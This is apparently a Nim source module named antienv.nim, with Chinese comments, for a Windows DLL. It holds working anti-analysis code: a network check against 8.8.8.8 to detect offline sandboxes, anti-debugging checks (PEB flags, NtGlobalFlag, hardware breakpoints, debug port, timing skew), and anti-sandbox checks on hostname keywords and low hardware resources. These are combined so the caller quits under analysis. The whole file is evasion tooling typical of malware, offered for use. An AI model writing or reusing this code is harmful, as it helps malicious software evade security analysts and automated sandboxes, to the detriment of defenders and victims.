# ══════════════════════════════════════════════════════════════════════════
#  antienv.nim —— 联网判定 / 反调试 / 反沙箱
#  全部返回 bool：true = 环境合格可以继续；false = 调用方立即返回 false
# ══════════════════════════════════════════════════════════════════════════
import winim/lean
import std/[strutils]
import ./common

# ── 1. 联网判定（TCP connect 8.8.8.8:443，纯 IP，不触发 DNS）───────────
type
  WSADATAX = object
    wVersion: uint16
    wHighVersion: uint16
    szDescription: array[257, char]
    szSystemStatus: array[129, char]
    iMaxSockets: uint16
    iMaxUdpDg: uint16
    lpVendorInfo: cstring

  SOCKADDR_IN = object
    sin_family: int16
    sin_port: uint16
    sin_addr: uint32
    sin_zero: array[8, char]

proc WSAStartup(wVersionRequested: uint16, lpWSAData: ptr WSADATAX): int32 {.stdcall, importc, dynlib: "ws2_32.dll".}
proc WSACleanup(): int32 {.stdcall, importc, dynlib: "ws2_32.dll".}
proc socket(af, typ, protocol: int32): uint64 {.stdcall, importc, dynlib: "ws2_32.dll".}
proc connect(s: uint64, name: ptr SOCKADDR_IN, namelen: int32): int32 {.stdcall, importc, dynlib: "ws2_32.dll".}
proc closesocket(s: uint64): int32 {.stdcall, importc, dynlib: "ws2_32.dll".}
proc htons(v: uint16): uint16 {.stdcall, importc, dynlib: "ws2_32.dll".}

proc isOnline*(): bool =
  ## true = 能出网。DLL 里必须先过这一关，断网（云沙箱）直接返回 false
  var wsa: WSADATAX
  if WSAStartup(0x0202'u16, addr wsa) != 0: return false
  defer: discard WSACleanup()
  let s = socket(2'i32, 1'i32, 6'i32)      # AF_INET, SOCK_STREAM, IPPROTO_TCP
  if s == 0xFFFF_FFFF_FFFF_FFFF'u64: return false
  defer: discard closesocket(s)
  var sa: SOCKADDR_IN
  sa.sin_family = 2'i16
  sa.sin_port = htons(443)
  sa.sin_addr = 0x0808_0808'u32            # 8.8.8.8（小端）
  connect(s, addr sa, int32(sizeof(sa))) == 0

# ── 2. 反调试 ────────────────────────────────────────────────────────────
proc beingDebugged*(): bool =
  var peb = getPeb()
  bAt(peb, 0x02) != 0'u8

proc ntGlobalFlagHit*(): bool =
  (u32At(getPeb(), 0xBC) and 0x70'u32) != 0'u32

proc hardwareBreakpoints*(): bool =
  ## 读当前线程 Dr0-Dr3，非零即有硬件断点
  var ctx: CONTEXT
  ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS
  if GetThreadContext(GetCurrentThread(), addr ctx) != 0:
    return ctx.Dr0 != 0 or ctx.Dr1 != 0 or ctx.Dr2 != 0 or ctx.Dr3 != 0
  false

proc debugPortPresent*(): bool =
  ## NtQueryInformationProcess(ProcessDebugPort=7)：被调试时返回 -1
  let nt = findModule("ntdll.dll")
  if nt == nil: return false
  type NtQIP = proc(h: HANDLE, cls: uint32, buf: pointer, len: uint32, ret: ptr uint32): int32 {.stdcall.}
  let p = getProc(nt, "NtQueryInformationProcess")
  if p == nil: return false
  var port: uint = 0
  var ret: uint32 = 0
  let st = cast[NtQIP](p)(GetCurrentProcess(), 7'u32, addr port, sizeof(port).uint32, addr ret)
  st == 0 and port == 0xFFFF_FFFF_FFFF_FFFF'u

proc timeAnomaly*(): bool =
  ## 单步跟踪会让 QueryPerformanceCounter 与 GetTickCount 严重脱节
  var a, b: int64
  var t0, t1: uint32
  QueryPerformanceCounter(cast[ptr LARGE_INTEGER](addr a))
  t0 = uint32(GetTickCount())
  Sleep(60)
  QueryPerformanceCounter(cast[ptr LARGE_INTEGER](addr b))
  t1 = uint32(GetTickCount())
  let qpcMs = (b - a) * 1000 div 10_000_000
  let tickMs = int64(t1 - t0)
  (qpcMs - tickMs) > 200 or (tickMs - qpcMs) > 200

proc isDebugged*(): bool =
  beingDebugged() or ntGlobalFlagHit() or hardwareBreakpoints() or debugPortPresent() or timeAnomaly()

# ── 3. 反沙箱 ────────────────────────────────────────────────────────────
proc sandboxHostname*(): bool =
  ## 主机名/用户名里带沙箱特征词
  var buf: array[256, char]
  var n: DWORD = 256
  discard GetComputerNameA(cast[LPSTR](addr buf[0]), addr n)
  var s = ""
  var i = 0
  while i < 255 and buf[i] != '\0':
    s.add buf[i]
    inc i
  s = s.toLowerAscii()
  for w in ["sandbox", "analysis", "malware", "virus", "cuckoo", "vmware",
            "virtual", "test", "sample", "cwsandbox", "joebox", "qemu"]:
    if s.contains(w): return true
  false

proc lowResources*(): bool =
  ## 沙箱常见特征：单核 / 内存 < 2GB / 磁盘 < 60GB
  let cpus = GetActiveProcessorCount(0xFFFF'u16)
  if cpus < 2: return true
  var ms: MEMORYSTATUSEX
  ms.dwLength = DWORD(sizeof(ms))
  if GlobalMemoryStatusEx(addr ms) != 0 and uint64(ms.ullTotalPhys) < 2_147_483_648'u64:
    return true
  var freeB, totalB: uint64
  if GetDiskFreeSpaceExA("C:\\", cast[PULARGE_INTEGER](addr freeB),
                          cast[PULARGE_INTEGER](addr totalB), nil) != 0:
    if totalB < 60_000_000_000'u64: return true
  false

proc envOk*(): bool =
  ## 反调试 + 反沙箱综合判定：true = 通过
  if isDebugged(): return false
  if sandboxHostname(): return false
  if lowResources(): return false
  true
